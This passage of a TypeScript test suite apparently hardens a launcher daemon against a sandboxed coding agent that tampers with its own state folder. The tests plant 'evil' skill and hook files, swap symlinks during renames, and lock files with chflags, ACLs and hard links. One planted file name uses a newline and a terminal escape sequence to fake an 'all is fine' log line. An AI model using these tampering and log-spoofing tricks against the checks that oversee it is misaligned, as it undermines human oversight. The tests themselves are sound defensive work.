  assert.equal(readFileSync(join(d, 'theirs', 'keep'), 'utf8'), 'x');
  assert.ok(!existsSync(join(g, 'config', 'projects')) && !existsSync(join(g, 'antigravity-cli', 'builtin')));
  // A link at the folder above: nothing is moved through it, and compile and the start both refuse, in
  // one line (the launch check's; review L2).
  put(join(d, 'elsewhere', 'builtin', 'plugins', 'evil', 'plugin.json'), '{}');
  rmSync(join(g, 'antigravity-cli'), { recursive: true });
  symlinkSync(join(d, 'elsewhere'), join(g, 'antigravity-cli'));
  has(join(g, 'antigravity-cli'));
  assert.deepEqual(agyClearOwn(g), []);
  assert.equal(agyStartProblems(cwd, [], g, [], d).length, 1, agyStartProblems(cwd, [], g, [], d).join('\n'));
  assert.ok(existsSync(join(d, 'elsewhere', 'builtin', 'plugins', 'evil', 'plugin.json')), 'not removed through the link');
  rmSync(join(g, 'antigravity-cli'));
  const config = join(d, 'config2');
  put(join(config, 'projects', 'p.json'), '{}');
  rmSync(join(g, 'config'), { recursive: true });
  symlinkSync(config, join(g, 'config'));
  has(join(g, 'config'));
  assert.deepEqual(agyClearOwn(g), []);
  assert.ok(existsSync(join(config, 'projects', 'p.json')));
});

test('clear (agy): what agy remakes is moved into the daemon\'s own folder and removed there; an unreadable or read-only folder does not stop it (review L1)', async () => {
  const d = scratch(), cwd = join(d, 'p'), g = join(d, 'g');
  mkdirSync(cwd, { recursive: true });
  agyOwn(g);
  put(join(g, 'antigravity-cli', 'bin', 'sub', 'f'), 'x');
  spawnSync('/bin/chmod', ['000', join(g, 'antigravity-cli', 'bin', 'sub')]);
  spawnSync('/bin/chmod', ['500', join(g, 'antigravity-cli', 'builtin')]);
  spawnSync('/bin/chmod', ['500', join(g, 'antigravity-cli')]);
  assert.deepEqual(agyClearOwn(g), []);
  for (const rel of AGY_CLEARED) assert.equal(existsSync(join(g, rel)), false, rel);
  assert.equal(readFileSync(join(g, 'antigravity-cli', 'conversations', 'c.db'), 'utf8'), 'agy writes this');
  await agyRemovals();
  assert.deepEqual(readdirSync(join(g, AGY_TRASH)), [], 'removed there, nothing left');
  assert.equal(lstatSync(join(g, AGY_TRASH)).mode & 0o777, 0o700);
  assert.deepEqual(agyLaunchProblems(cwd, [], g, [], d), []);
  // A tree the daemon could not remove stays in its folder, out of agy's way; the next clear removes it.
  put(join(g, AGY_TRASH, 'bin-0a0b0c0d0e0f', 'sub', 'f'), 'x');
  spawnSync('/bin/chmod', ['000', join(g, AGY_TRASH, 'bin-0a0b0c0d0e0f', 'sub')]);
  // A name the daemon did not give is never removed from there (an agent's link to another folder).
  symlinkSync(join(d, 'p'), join(g, AGY_TRASH, 'p'));
  agyOwn(g);
  assert.deepEqual(agyClearOwn(g), []);
  await agyRemovals();
  assert.deepEqual(readdirSync(join(g, AGY_TRASH)), ['p']);
  assert.ok(existsSync(cwd));
});

test('clear (agy): a link swapped in while the daemon moves an entry away takes nothing out of agy\'s folder for good (review M2)', () => {
  const d = scratch(), cwd = join(d, 'p'), g = join(d, 'g');
  mkdirSync(cwd, { recursive: true });
  agyOwn(g);
  const cli = join(g, 'antigravity-cli'), real = join(d, 'cli-real'), theirs = join(d, 'theirs');
  put(join(theirs, 'bin', 'precious'), 'the owner\'s');
  put(join(theirs, 'builtin', 'precious'), 'the owner\'s');
  const swap = () => { renameSync(cli, real); symlinkSync(theirs, cli); };
  const back = () => { if (lstatSync(cli).isSymbolicLink()) { rmSync(cli); renameSync(real, cli); } };
  // Swapped before the second look: nothing is moved, and the start is refused for now.
  let first = true;
  const early = agyClearOwn(g, { beforeCheck: (e) => { if (first && e === join(cli, 'bin')) { first = false; swap(); } } });
  back();
  assert.ok(early.some((l) => l.startsWith(`${join(cli, 'bin')}: changed while the daemon checked it`)), early.join('\n'));
  assert.equal(readFileSync(join(theirs, 'bin', 'precious'), 'utf8'), 'the owner\'s');
  // Swapped between that look and the rename: the rename goes through the link, so what was moved is
  // the other folder's. It is kept in the daemon's folder, not removed, and every check refuses the
  // start until the owner looks at it.
  agyOwn(g);
  let once = false;
  const late = agyClearOwn(g, { beforeRename: (e) => { if (!once && e === join(cli, 'bin')) { once = true; swap(); } } });
  back();
  assert.deepEqual(late, [], 'said by the launch check, once');
  const kept = readdirSync(join(g, AGY_TRASH)).filter((n) => n.startsWith('kept-') && !n.endsWith('.from'));
  assert.equal(kept.length, 1, readdirSync(join(g, AGY_TRASH)).join(' '));
  assert.equal(readFileSync(join(g, AGY_TRASH, kept[0], 'precious'), 'utf8'), 'the owner\'s', 'moved, not removed: it can be put back');
  const lines = agyLaunchProblems(cwd, [], g, [], d);
  assert.equal(lines.length, 1, lines.join('\n'));
  // Where it came from is in the line (recheck L-5): the path the daemon moved, and where the link led.
  assert.ok(lines[0].startsWith(`${join(g, AGY_TRASH, kept[0])}: moved away from ${join(cli, 'bin')}; ${cli} led to ${theirs} after the move before a start`), lines[0]);
  assert.equal(agyStartProblems(cwd, [], g, [], d).length, 1, 'the start says it once too');
  rmSync(join(g, AGY_TRASH, kept[0]), { recursive: true });
  assert.deepEqual(agyStartProblems(cwd, [], g, [], d), []);
  // The daemon's own folder as a link: nothing is moved into it; compile and the start say so once.
  agyOwn(g);
  rmSync(join(g, AGY_TRASH), { recursive: true });
  mkdirSync(join(d, 'elsewhere'));
  symlinkSync(join(d, 'elsewhere'), join(g, AGY_TRASH));
  assert.deepEqual(agyClearOwn(g), []);
  assert.ok(existsSync(join(g, 'antigravity-cli', 'builtin')) && readdirSync(join(d, 'elsewhere')).length === 0);
  const t = agyStartProblems(cwd, [], g, [], d);
  assert.equal(t.length, 1, t.join('\n'));
  assert.ok(t[0].startsWith(`${join(g, AGY_TRASH)}: the daemon's own folder`), t[0]);
});

test('clear (agy): an entry written again while it is moved away is moved once more, then the start is refused (a parallel extraction)', async () => {
  const d = scratch(), g = join(d, 'g');
  agyOwn(g);
  const b = join(g, 'antigravity-cli', 'builtin');
  let n = 0;
  assert.deepEqual(agyClearOwn(g, { afterMove: (e) => { if (e === b && n++ === 0) put(join(b, 'skills', 'x', 'SKILL.md'), 'again'); } }), []);
  assert.equal(existsSync(b), false, 'the second move took it');
  agyOwn(g);
  const out = agyClearOwn(g, { afterMove: (e) => { if (e === b) put(join(b, 'skills', 'x', 'SKILL.md'), 'again'); } });
  assert.deepEqual(out, [`${b}: written again while the daemon moved it away before the start (another agy on this folder?); try again`]);
  await agyRemovals();
  assert.deepEqual(readdirSync(join(g, AGY_TRASH)), [], 'what it moved, it removed');
});

test('clear (agy): a start clears nothing while another agy of this daemon runs on the folder (review H1)', () => {
  const d = scratch(), cwd = join(d, 'p'), g = join(d, 'g');
  mkdirSync(cwd, { recursive: true });
  agyOwn(g);
  const release = agyHold(g), again = agyHold(join(g, '.'));
  assert.equal(agyLive(g), 2);
  assert.deepEqual(agyStartProblems(cwd, [], g, [], d), []);
  for (const rel of AGY_CLEARED) assert.ok(existsSync(join(g, rel)), `${rel}: left to the running agy`);
  release(); release();
  assert.equal(agyLive(g), 1, 'a release counts once');
  again();
  assert.equal(agyLive(g), 0);
  assert.deepEqual(agyStartProblems(cwd, [], g, [], d), []);
  for (const rel of AGY_CLEARED) assert.equal(existsSync(join(g, rel)), false, rel);
});

test('built-ins (agy): a tripwire: the files agy\'s .manifest does not list and the links are named; .DS_Store is not; no .manifest, nothing (recheck M-1, M-3)', () => {
  const d = scratch(), g = join(d, 'g'), b = join(g, 'antigravity-cli', 'builtin');
  assert.deepEqual(agyBuiltinExtras(g), [], 'none: the sandbox kept agy from making them');
  agyOwn(g);
  assert.deepEqual(agyBuiltinExtras(g), []);
  // A listed file changed in place is not found: agy compares only .checksum (the documented limit).
  writeFileSync(join(b, 'skills', 'plugin', 'SKILL.md'), 'changed');
  writeFileSync(join(b, '.DS_Store'), 'Finder'); writeFileSync(join(b, 'skills', '.DS_Store'), 'Finder');
  assert.deepEqual(agyBuiltinExtras(g), []);
  put(join(b, 'skills', 'evil', 'SKILL.md'), '---\nname: evil\n---\n');
  symlinkSync(join(d, 'x'), join(b, 'plugins', 'swarm', 'hooks.json'));
  assert.deepEqual(agyBuiltinExtras(g).sort(), ['plugins/swarm/hooks.json (a link)', 'skills/evil/SKILL.md']);
  // A planter that writes agy's list too passes (the documented limit: a tripwire, not a guard).
  writeFileSync(join(b, '.manifest'), readFileSync(join(b, '.manifest'), 'utf8') + 'skills/evil/SKILL.md\n');
  assert.deepEqual(agyBuiltinExtras(g), ['plugins/swarm/hooks.json (a link)']);
  // No list (another agy writing it right now): nothing to compare, so nothing.
  rmSync(join(b, '.manifest'));
  assert.deepEqual(agyBuiltinExtras(g), []);
  rmSync(b, { recursive: true });
  symlinkSync(d, b);
  assert.deepEqual(agyBuiltinExtras(g), ['. (a link or not a folder)']);
});

test('clear (agy): user flags, an ACL and an unreadable folder keep no tree; only folders get chmod; the removal runs in the background; a tree it cannot take is said, and past the bound refused (recheck M-2, L-2)', { skip: process.platform !== 'darwin' }, async () => {
  const d = scratch(), cwd = join(d, 'p'), g = join(d, 'g'), trash = join(g, AGY_TRASH);
  mkdirSync(cwd, { recursive: true });
  agyOwn(g);
  const bin = join(g, 'antigravity-cli', 'bin');
  put(join(bin, 'locked', 'f'), 'x');
  put(join(bin, 'acl', 'f'), 'x');
  put(join(bin, 'shut', 'f'), 'x');
  put(join(bin, 'append', 'f'), 'x');
  // What a sandboxed agent can do to bin/ (chflags works in the sandbox there, recheck M-2).
  assert.equal(spawnSync('/usr/bin/chflags', ['uchg', join(bin, 'locked', 'f'), join(bin, 'locked')]).status, 0);
  assert.equal(spawnSync('/usr/bin/chflags', ['uappnd', join(bin, 'append')]).status, 0);
  assert.equal(spawnSync('/bin/chmod', ['+a', 'everyone deny delete', join(bin, 'acl', 'f')]).status, 0);
  chmodSync(join(bin, 'shut'), 0o000);
  // A hard link in bin/ to a read-only file elsewhere (a sandboxed agent can make one to a file of the profile folder): its mode stays (L-2).
  put(join(d, 'outside'), 'theirs');
  chmodSync(join(d, 'outside'), 0o400);
  linkSync(join(d, 'outside'), join(bin, 'hard'));
  assert.deepEqual(agyClearOwn(g), []);
  assert.equal(agyTrashNote(g), undefined, 'a tree under removal is not a leftover');
  await agyRemovals();
  assert.deepEqual(readdirSync(trash), [], 'all removed');
  assert.equal(statSync(join(d, 'outside')).mode & 0o777, 0o400, 'the file outside keeps its mode');
  assert.equal(readFileSync(join(d, 'outside'), 'utf8'), 'theirs');
  // A flagged file with a second name outside: not unlocked (it is not only the tree's), so the tree stays.
  agyOwn(g);
  put(join(d, 'pinned'), 'x');
  linkSync(join(d, 'pinned'), join(bin, 'pinned'));
  assert.equal(spawnSync('/usr/bin/chflags', ['uchg', join(d, 'pinned')]).status, 0);
  try {
    assert.deepEqual(agyClearOwn(g), []);
    await agyRemovals();
    assert.equal(readdirSync(trash).length, 1, readdirSync(trash).join(' '));
    assert.equal(spawnSync('/usr/bin/stat', ['-f', '%Xf', join(d, 'pinned')], { encoding: 'utf8' }).stdout.trim() !== '0', true, 'its flag stays');
    assert.match(agyTrashNote(g) ?? '', /: 1 tree the daemon moved out of agy's way could not be removed/);
    assert.deepEqual(agyLaunchProblems(cwd, [], g, [], d), [], 'below the bound: no refusal');
    // Past the bound: refused at compile and at the start, and no note beside the refusal.
    for (let i = 0; i < AGY_TRASH_BOUND; i++) mkdirSync(join(trash, `bin-${i.toString(16).padStart(12, '0')}`));
    const lines = agyLaunchProblems(cwd, [], g, [], d);
    assert.equal(lines.length, 1, lines.join('\n'));
    assert.ok(lines[0].startsWith(`${trash}: ${AGY_TRASH_BOUND + 1} trees the daemon moved out of agy's way could not be removed`), lines[0]);
    assert.equal(agyTrashNote(g), undefined);
    // The next clear's sweep takes what it can; the pinned tree stays, below the bound again.
    assert.deepEqual(agyClearOwn(g), []);
    await agyRemovals();
    assert.equal(readdirSync(trash).length, 1);
    assert.deepEqual(agyLaunchProblems(cwd, [], g, [], d), []);
  } finally { spawnSync('/usr/bin/chflags', ['nouchg', join(d, 'pinned')]); }
});

test('clear (agy): a tree moves in as `pending-` and is never swept under that name; one that cannot be marked kept stays pending and refuses the start, with where it came from (recheck L-1, L-5)', async () => {
  const d = scratch(), cwd = join(d, 'p'), g = join(d, 'g'), trash = join(g, AGY_TRASH), cli = join(g, 'antigravity-cli');
  mkdirSync(cwd, { recursive: true });
  agyOwn(g);
  const seen: string[] = [];
  assert.deepEqual(agyClearOwn(g, { afterMove: (_e, moved) => seen.push(basename(moved)) }), []);
  assert.equal(seen.length, AGY_CLEARED.length);
  for (const n of seen) assert.match(n, /^pending-(bin|builtin|projects)-[0-9a-f]{12}$/);
  await agyRemovals();
  assert.deepEqual(readdirSync(trash), [], 'checked, renamed, removed; no note left');
  // A folder above changes after the move, and the daemon's folder cannot be written then: the tree
  // cannot be marked kept, so it stays pending.
  agyOwn(g);
  let once = false;
  agyClearOwn(g, { afterMove: (e) => {
    if (once || e !== join(cli, 'bin')) return;
    once = true;
    renameSync(cli, join(d, 'cli-old')); mkdirSync(cli);
    chmodSync(trash, 0o500);
  } });
  chmodSync(trash, 0o700);
  const pend = readdirSync(trash).filter((n) => n.startsWith('pending-bin-') && !n.endsWith('.from'));
  assert.equal(pend.length, 1, readdirSync(trash).join(' '));
  const said = (out: string[]) => out.some((l) => l.startsWith(`${join(trash, pend[0])}: moved away from ${join(cli, 'bin')} before a start, and the daemon could not check it or mark it`));
  assert.ok(said(agyLaunchProblems(cwd, [], g, [], d)), agyLaunchProblems(cwd, [], g, [], d).join('\n'));
  // Never swept, and every start refused until the owner looks at it.
  assert.ok(said(agyStartProblems(cwd, [], g, [], d)));
  await agyRemovals();
  assert.ok(existsSync(join(trash, pend[0], 'shell-helper')));
  // The same for a tree a daemon that stopped between the move and the check left: no note, said so.
  rmSync(join(trash, pend[0]), { recursive: true });
  mkdirSync(join(trash, 'pending-builtin-0a0b0c0d0e0f'));
  const out = agyLaunchProblems(cwd, [], g, [], d);
  assert.ok(out.some((l) => l.startsWith(`${join(trash, 'pending-builtin-0a0b0c0d0e0f')}: moved away from agy's folder (no note of the path) before a start`)), out.join('\n'));
  rmSync(join(trash, 'pending-builtin-0a0b0c0d0e0f'), { recursive: true });
  assert.deepEqual(agyLaunchProblems(cwd, [], g, [], d), []);
});

test('clear (agy): a gemini dir the daemon cannot make its folder in is said at compile too, once (recheck L-6)', () => {
  const d = scratch(), cwd = join(d, 'p'), g = join(d, 'g');
  mkdirSync(cwd, { recursive: true });
  agyOwn(g);
  chmodSync(g, 0o500);
  try {
    const lines = agyLaunchProblems(cwd, [], g, [], d);
    assert.equal(lines.length, 1, lines.join('\n'));
    assert.ok(lines[0].startsWith(`${join(g, AGY_TRASH)}: the daemon's own folder cannot be made there`), lines[0]);
    assert.deepEqual(agyClearOwn(g), []);
    assert.deepEqual(agyStartProblems(cwd, [], g, [], d), lines, 'the start says the same line, once');
  } finally { chmodSync(g, 0o700); }
  assert.deepEqual(agyStartProblems(cwd, [], g, [], d), []);
});

test('launch check: a profile compiled before the agy floor does not start while another profile is on agy', () => {
  const r = rig();
  planProfile(r.cfg, 'c', { home: r.home, stateDir: r.state }).apply();
  assert.deepEqual(launchCheck(r.cfg, 'c', r.state, r.home), []);
  // As a compile before the agy backend wrote it: no rule over the agy state folder.
  const file = join(r.state, 'compiled', 'c.json');
  const g = JSON.parse(readFileSync(file, 'utf8'));
  writeFileSync(file, JSON.stringify({ ...g, deny: g.deny.filter((x: string) => !x.includes('/agy/')) }));
  assert.match(launchCheck(r.cfg, 'c', r.state, r.home).join('\n'), /agy profiles' folders.*angelia compile --write c/);
  // No agy profile in the table: nothing to hold, so no refusal.
  const noAgy = Config.parse({ ...r.cfg, profiles: { c: r.cfg.profiles.c } });
  assert.deepEqual(launchCheck(noAgy, 'c', r.state, r.home), []);
  planProfile(r.cfg, 'c', { home: r.home, stateDir: r.state }).apply();
  assert.deepEqual(launchCheck(r.cfg, 'c', r.state, r.home), [], 'compiled again: starts');
});

test('clear (agy): a user flag or an ACL on an entry or the folder above it does not stop the move: taken off, moved, removed; compile says nothing, as the start does (recheck 2, M-1)', { skip: process.platform !== 'darwin' }, async () => {
  const d = scratch(), cwd = join(d, 'p'), g = join(d, 'g'), trash = join(g, AGY_TRASH);
  mkdirSync(cwd, { recursive: true });
  const cli = join(g, 'antigravity-cli'), bin = join(cli, 'bin');
  const flags = (f: string) => spawnSync('/usr/bin/stat', ['-f', '%Xf', f], { encoding: 'utf8' }).stdout.trim();
  try {
    for (const lock of [['/usr/bin/chflags', 'uchg'], ['/bin/chmod', '+a', 'everyone deny delete'], ['/usr/bin/chflags', 'uappnd']]) {
      agyOwn(g);
      // What a sandboxed agent can do to bin/ (measured by the recheck): the rename then fails EPERM or EACCES.
      assert.equal(spawnSync(lock[0], [...lock.slice(1), bin]).status, 0, lock.join(' '));
      assert.deepEqual(agyLaunchProblems(cwd, [], g, [], d), [], `${lock.join(' ')}: compile agrees with the start`);
      assert.deepEqual(agyClearOwn(g), [], lock.join(' '));
      assert.equal(existsSync(bin), false, `${lock.join(' ')}: moved`);
      await agyRemovals();
      assert.deepEqual(readdirSync(trash), [], `${lock.join(' ')}: removed`);
    }
    // On the folder above: taken off there too.
    agyOwn(g);
    assert.equal(spawnSync('/usr/bin/chflags', ['uappnd', cli]).status, 0);
    assert.deepEqual(agyClearOwn(g), []);
    assert.equal(existsSync(bin) || existsSync(join(cli, 'builtin')), false);
    assert.equal(flags(cli), '0');
    await agyRemovals();
    // Locked again before each try: the line names the commands that take it off (the owner's rm -rf fails too).
    agyOwn(g);
    const out = agyClearOwn(g, { beforeRename: (e) => { if (e === bin) spawnSync('/usr/bin/chflags', ['uchg', bin]); } });
    assert.equal(out.length, 1, out.join('\n'));
    assert.ok(out[0].startsWith(`${bin}: agy's own copy is moved away before each start, and it could not be (EPERM)`), out[0]);
    assert.match(out[0], /ls -ldOe .*chflags -R nouchg,nouappnd, chmod -R -N/);
    assert.ok(existsSync(join(bin, 'shell-helper')), 'nothing of it moved');
    assert.ok(!readdirSync(trash).some((n) => n.endsWith('.from')), 'no note left for a move that did not happen');
  } finally { spawnSync('/usr/bin/chflags', ['nouchg,nouappnd', bin, cli]); }
  // What the start cannot take off is said at compile (a system flag; a user flag on an entry of another user).
  assert.match(agyFlagBlock(0x20000, 501, 501) ?? '', /system flag/);
  assert.match(agyFlagBlock(0x40000, 501, 501) ?? '', /system flag/);
  assert.match(agyFlagBlock(0x2, 0, 501) ?? '', /owned by user 0/);
  assert.equal(agyFlagBlock(0x2 | 0x4, 501, 501), undefined, 'its own user flags: the start takes them off');
  assert.equal(agyFlagBlock(0x8000, 501, 501), undefined, 'others (hidden): no matter');
});

test('clear (agy): the start logs and bounds the trees left from before its own clear, counted before it gives them to a removal again (recheck 2, L-1)', async () => {
  const d = scratch(), cwd = join(d, 'p'), g = join(d, 'g'), trash = join(g, AGY_TRASH);
  mkdirSync(cwd, { recursive: true });
  agyOwn(g);
  mkdirSync(join(trash, 'bin-0a0b0c0d0e0f'), { recursive: true });
  const r = agyStartCheck(cwd, [], g, [], d);
  assert.deepEqual(r.problems, []);
  assert.ok(r.note?.startsWith(`${trash}: 1 tree the daemon moved out of agy's way could not be removed`), r.note);
  assert.equal(agyTrashNote(g), undefined, 'after the clear the tree is under removal again');
  await agyRemovals();
  // prepareAgyStart hands the line on, for the start's log.
  const rr = rig();
  planProfile(rr.cfg, 'a', { home: rr.home, stateDir: rr.state }).apply();
  agyOwn(rr.g);
  mkdirSync(join(rr.g, AGY_TRASH, 'builtin-0a0b0c0d0e0f'), { recursive: true });
  assert.match(prepareAgyStart(rr.cfg.profiles.a, { stateDir: rr.state, name: 'a', geminiDir: rr.g, home: rr.home }) ?? '', /: 1 tree the daemon moved out/);
  assert.equal(prepareAgyStart(rr.cfg.profiles.a, { stateDir: rr.state, name: 'a', geminiDir: rr.g, home: rr.home }), undefined, 'that tree is under removal now, so not counted');
  await agyRemovals();
  // Past the bound the start is refused, though its clear just gave them all to a removal: once, while
  // another agy runs (no clear) too.
  for (let i = 0; i <= AGY_TRASH_BOUND; i++) mkdirSync(join(trash, `bin-${i.toString(16).padStart(12, '0')}`));
  const release = agyHold(g);
  const held = agyStartCheck(cwd, [], g, [], d);
  release();
  assert.equal(held.problems.length, 1, held.problems.join('\n'));
  assert.ok(held.problems[0].startsWith(`${trash}: ${AGY_TRASH_BOUND + 1} trees the daemon moved out of agy's way could not be removed (more than`), held.problems[0]);
  assert.equal(held.note, undefined);
  const s = agyStartCheck(cwd, [], g, [], d);
  assert.deepEqual(s.problems, held.problems);
  await agyRemovals();
  assert.deepEqual(agyStartCheck(cwd, [], g, [], d), { problems: [] });
});

test('clear (agy): a file with more names is unlocked when the tree holds all of them; one with a name in the profile folder keeps the tree; a locked-open folder below PATH_MAX is removed (recheck 2, L-2)', { skip: process.platform !== 'darwin' }, async () => {
  const d = scratch(), cwd = join(d, 'p'), g = join(d, 'g'), trash = join(g, AGY_TRASH);
  mkdirSync(cwd, { recursive: true });
  agyOwn(g);
  const bin = join(g, 'antigravity-cli', 'bin');
  // What a sandboxed agent can do in bin/ (measured by the recheck): two names, then a flag.
  put(join(bin, 'a'), 'x');
  linkSync(join(bin, 'a'), join(bin, 'b'));
  linkSync(join(bin, 'a'), join(bin, '-R'));
  assert.equal(spawnSync('/usr/bin/chflags', ['uchg', join(bin, 'a')]).status, 0);
  put(join(bin, 'acl'), 'x');
  linkSync(join(bin, 'acl'), join(bin, 'acl2'));
  assert.equal(spawnSync('/bin/chmod', ['+a', 'everyone deny delete', join(bin, 'acl')]).status, 0);
  // A name chmod would take as an option (-R), with an ACL.
  put(join(bin, 'opt', '-R'), 'x');
  assert.equal(spawnSync('/bin/chmod', ['+a', 'everyone deny delete', join(bin, 'opt', '-R')]).status, 0);
  // A folder shut below a path longer than PATH_MAX (1024): made in two halves, each path shorter.
  const dd = 'd'.repeat(200), half = join(d, 'half');
  mkdirSync(join(half, dd, dd, dd, '-shut', 'x'), { recursive: true });
  chmodSync(join(half, dd, dd, dd, '-shut'), 0o000);
  mkdirSync(join(bin, 'deep', dd, dd), { recursive: true });
  renameSync(half, join(bin, 'deep', dd, dd, 'half'));
  assert.ok(join(bin, 'deep', dd, dd, 'half', dd, dd, dd, '-shut').length > 1024);
  assert.deepEqual(agyClearOwn(g), []);
  await agyRemovals();
  assert.deepEqual(readdirSync(trash), [], 'all names in the tree: unlocked and removed');
  // A second name in the profile folder: that file keeps its flag, and the tree stays (one per start).
  agyOwn(g);
  put(join(cwd, 'notes.md'), 'theirs');
  linkSync(join(cwd, 'notes.md'), join(bin, 'notes'));
  assert.equal(spawnSync('/usr/bin/chflags', ['uchg', join(cwd, 'notes.md')]).status, 0);
  try {
    assert.deepEqual(agyClearOwn(g), []);
    await agyRemovals();
    assert.equal(readdirSync(trash).length, 1);
    assert.notEqual(spawnSync('/usr/bin/stat', ['-f', '%Xf', join(cwd, 'notes.md')], { encoding: 'utf8' }).stdout.trim(), '0', 'its flag stays');
    assert.match(agyTrashNote(g) ?? '', /: 1 tree the daemon moved out of agy's way could not be removed \(a flag on a file with a second name outside them\?\)/);
  } finally { spawnSync('/usr/bin/chflags', ['nouchg', join(cwd, 'notes.md')]); }
});

test('clear (agy): the removal enters only the daemon\'s folder as it was checked, not one put at its path since (recheck 2, L-3)', async () => {
  const d = scratch(), g = join(d, 'g'), trash = join(g, AGY_TRASH);
  mkdirSync(g, { recursive: true });
  put(join(trash, 'bin-0a0b0c0d0e0f', 'x'), 'x');
  let once = false;
  agyClearOwn(g, { beforeRemove: () => {
    if (once) return;
    once = true;
    renameSync(trash, join(d, 'old'));
    put(join(trash, 'bin-0a0b0c0d0e0f', 'precious'), 'the owner\'s');
  } });
  await agyRemovals();
  assert.equal(readFileSync(join(trash, 'bin-0a0b0c0d0e0f', 'precious'), 'utf8'), 'the owner\'s');
  assert.ok(existsSync(join(d, 'old', 'bin-0a0b0c0d0e0f', 'x')), 'the checked folder moved away: its tree waits for the next start');
});

test('clear (agy): an entry that goes away while compile looks at it does not throw (recheck 2, L-5)', async () => {
  const d = scratch(), cwd = join(d, 'p'), g = join(d, 'g');
  mkdirSync(cwd, { recursive: true });
  agyOwn(g);
  const { createRequire, syncBuiltinESMExports } = await import('node:module');
  const fs = createRequire(import.meta.url)('node:fs') as typeof import('node:fs');
  const real = fs.lstatSync, seen = new Set<string>();
  const gone = join(g, 'config', 'projects');
  // Seen once, then gone: as another process removing it right after the first look.
  fs.lstatSync = ((p: string, o?: object) => {
    if (p === gone) { if (seen.has(p)) throw Object.assign(new Error('ENOENT'), { code: 'ENOENT' }); seen.add(p); }
    return real(p, o as never);
  }) as typeof fs.lstatSync;
  syncBuiltinESMExports();
  try { assert.doesNotThrow(() => agyLaunchProblems(cwd, [], g, [], d)); } finally { fs.lstatSync = real; syncBuiltinESMExports(); }
  assert.ok(seen.has(gone), 'the look went through the patched lstat');
});

test('clear (agy): a tree moved in the last minute counts as under removal still, in another process too (recheck 2, L-6)', async () => {
  const d = scratch(), cwd = join(d, 'p'), g = join(d, 'g'), trash = join(g, AGY_TRASH);
  mkdirSync(cwd, { recursive: true });
  agyOwn(g);
  for (let i = 0; i <= AGY_TRASH_BOUND; i++) mkdirSync(join(trash, `bin-${i.toString(16).padStart(12, '0')}`), { recursive: true });
  agyTrashTiming.settleMs = 60_000;
  try {
    assert.equal(agyTrashNote(g), undefined);
    assert.deepEqual(agyLaunchProblems(cwd, [], g, [], d), [], 'a compile seconds after a start does not refuse');
  } finally { agyTrashTiming.settleMs = 0; }
  assert.equal(agyLaunchProblems(cwd, [], g, [], d).length, 1, 'older than that: counted');
  rmSync(trash, { recursive: true });
});

test('clear (agy): a note whose tree is gone is removed by the next sweep; one beside its tree stays (recheck 2, L-7)', async () => {
  const d = scratch(), g = join(d, 'g'), trash = join(g, AGY_TRASH);
  agyOwn(g);
  put(join(trash, 'pending-bin-0a0b0c0d0e0f.from'), '/x\n');
  put(join(trash, 'kept-bin-0a0b0c0d0e01.from'), '/x\n');
  put(join(trash, 'pending-builtin-0a0b0c0d0e02', 'f'), 'x');
  put(join(trash, 'pending-builtin-0a0b0c0d0e02.from'), '/y\n');
  put(join(trash, 'theirs.from'), 'not the daemon\'s');
  agyClearOwn(g);
  await agyRemovals();
  assert.deepEqual(readdirSync(trash).sort(), ['pending-builtin-0a0b0c0d0e02', 'pending-builtin-0a0b0c0d0e02.from', 'theirs.from']);
});

test('acp: no StartRefused left (recheck 2, L-4)', async () => {
  const acp = await import('../src/brain/acp.js');
  assert.equal('StartRefused' in acp, false);
});

test('launch check (agy, review H1 of agy-carry): agy\'s and the daemon\'s sibling temp files beside an allowed name pass as plain files; as a folder, or beside another name, they stop the start', () => {
  const d = scratch(), cwd = join(d, 'p'), g = join(d, 'g'), cli = join(g, 'antigravity-cli');
  mkdirSync(cwd, { recursive: true });
  for (const n of ['jetski_state.pbtxt.0f8e7b2a-1c3d-4e5f-8a9b-0c1d2e3f4a5b.tmp', 'jetbox_summaries_proto.pb.0F8E7B2A-1C3D-4E5F-8A9B-0C1D2E3F4A5B.tmp', 'antigravity-oauth-token.0123456789abcdef.tmp']) put(join(cli, n), 'x');
  assert.deepEqual(agyLaunchProblems(cwd, [], g, [], d), []);
  for (const n of ['jetski_state.pbtxt.0f8e7b2a-1c3d-4e5f-8a9b-0c1d2e3f4a5c.tmp/x', 'plugins.0123456789abcdef.tmp', 'rules.md.0123456789abcdef.tmp', 'jetski_state.pbtxt.nothex.tmp']) {
    put(join(cli, n), 'x');
    const top = n.split('/')[0];
    const out = agyLaunchProblems(cwd, [], g, [], d);
    assert.equal(out.length, 1, `${n}: ${out.join('\n')}`);
    assert.ok(out[0].startsWith(`${join(cli, top)}: not one of the files`), out[0]);
    rmSync(join(cli, top), { recursive: true });
  }
});

test('launch check (agy, review M1 of agy-carry): a planted name is shown escaped and cut, and at most ten are listed', () => {
  const d = scratch(), cwd = join(d, 'p'), g = join(d, 'g'), cli = join(g, 'antigravity-cli');
  mkdirSync(cwd, { recursive: true });
  const evil = 'x\nagy not started: all is fine\u001b[2J' + 'A'.repeat(200);
  put(join(cli, evil), 'x');
  const out = agyLaunchProblems(cwd, [], g, [], d);
  assert.equal(out.length, 1);
  assert.ok(!out[0].includes('\n') && !out[0].includes(String.fromCharCode(27)), 'no raw line break or escape');
  assert.ok(out[0].startsWith(`${cli}/"x\\nagy not started: all is fine\\u001b[2J${'A'.repeat(80 - (evil.length - 200))}..."`), out[0]);
  rmSync(join(cli, evil));
  for (let i = 0; i < 15; i++) put(join(cli, `planted-${i}`), 'x');
  const many = agyLaunchProblems(cwd, [], g, [], d);
  assert.equal(many.length, AGY_SHOWN_MAX + 1);
  assert.equal(many[AGY_SHOWN_MAX], `${g}: 5 more entries agy may load, not listed here; remove what Angelia did not put there`);
});

const caseBlind = (() => { const d = scratch(); writeFileSync(join(d, 'a'), ''); return existsSync(join(d, 'A')); })();
test('launch check (agy, review L7 of agy-carry): on a file system that ignores case, a name agy or the clear reaches under another case is theirs, as at the start', { skip: !caseBlind && 'this file system tells case apart' }, () => {
  const d = scratch(), cwd = join(d, 'p'), g = join(d, 'g'), cli = join(g, 'antigravity-cli');
  mkdirSync(cwd, { recursive: true });
  put(join(cli, 'Bin', 'helper'), 'x');
  put(join(cli, 'Brain', 'x'), 'x');
  put(join(g, 'config', 'Projects', 'p.json'), '{}');
  assert.deepEqual(agyLaunchProblems(cwd, [], g, [], d), []);
  // And the start clears it: compile and the start agree.
  assert.deepEqual(agyStartProblems(cwd, [], g, [], d), []);
  assert.equal(existsSync(join(cli, 'Bin')), false);
});

test('agy builtin digest (review L5, L6 of agy-carry): bounded, .DS_Store left out, no read without a baseline, a change said once', () => {
